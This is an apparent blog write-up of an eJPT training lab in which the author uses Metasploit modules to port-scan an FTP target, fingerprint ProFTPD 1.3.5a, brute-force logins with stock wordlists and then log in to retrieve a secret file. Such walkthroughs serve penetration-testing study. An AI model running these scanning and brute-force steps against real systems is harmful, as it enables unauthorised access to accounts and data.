---
title: "FTP Enumeration - eJPT lab"
date: 2026-12-24 12:00:00 +0700
categories: [eJPT, Enumeration]
tags: [brute-forcing, auxiliary module, Metasploit]
# image: /assets/img/posts/box-name/cover.png   # optional cover image
---

> Perform FTP enumeration with Metasploit
{: .prompt-info }

## Overview

the Target is currently running an FTP server, let's use Metasploit for enumeration

- **Target:** `192.117.8.3`
- **Attacker:** `192.117.8.2`
- **OS:** `Linux`

## Recon

Let's use the port scanning module on MSF to see what service is running 

```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.117.8.3
run
```

![Port scan](/assets/posts/FTP_enum/recon.png)
_Port scan results_

## Enumeration

Let's use an auxiliary module to identify the version of the ftp server 

```bash
use auxiliary/scanner/ftp/ftp_version
options
set RHOSTS 192.117.8.3
run
```

![Version](/assets/posts/FTP_enum/version.png)
_Scanner result_ 

The FTP server is currently running ProFTPD 1.3.5a


Next, let's use the FTP login module to perform a brute-force attack to the FTP server

```bash
use auxiliary/scanner/ftp/ftp_login
set RHOSTS 192.117.8.3
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
```

![Brute_Force](/assets/posts/FTP_enum/brute.png)
_Credentails found_

## Exploitation

Now let's logged in the ftp server with the credentials sysadmin:654321 to see what's inside 

```bash
ftp 192.117.8.3
ls
```

![ftp](/assets/posts/FTP_enum/ftp.png)
_Logged in successfully_

Now type `get secret.txt` to download the secret file and cat it out in your kali machine 


## Proof / Loot

- Secret: 260ca9dd8a4577fc00b7bd5810298076 
- Credentials found: sysadmin:654321

## Lessons Learned

- First thing come to mind when Enum is to identify version first.
- Brute-forcing might overwhelmed the server.
- All brute-forcing materials can be found in /usr/share/wordlists or /usr/share/metasploit-framework/data/wordlists/.
